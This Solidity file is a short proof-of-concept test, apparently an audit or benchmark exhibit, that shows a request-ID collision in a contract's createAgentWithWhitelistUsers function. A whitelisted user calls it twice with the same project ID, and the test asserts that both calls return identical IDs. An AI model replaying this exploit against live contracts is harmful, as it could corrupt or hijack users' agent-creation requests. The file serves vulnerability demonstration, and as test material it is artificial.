// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xB0B);
        MockERC721 nft = new MockERC721();

        blueprint.setNFTContractAddress(address(nft));
        nft.mint(user, 1);
        blueprint.addWhitelistAddress(user);

        bytes32 pid = keccak256("whitelist-collision-project");
        string memory proposal = "proposal";
        string memory url1 = "url1";
        string memory url2 = "url2";

        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsers(pid, proposal, address(0), url1, 1);

        vm.prank(user);
        (bool ok2, bytes memory ret2) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)",
                pid,
                proposal,
                address(0),
                url2,
                1
            )
        );

        assertTrue(ok2, "second whitelist creation failed");
        bytes32 req2 = abi.decode(ret2, (bytes32));
        assertEq(req1, req2, "requestID did not collide");
    }
}
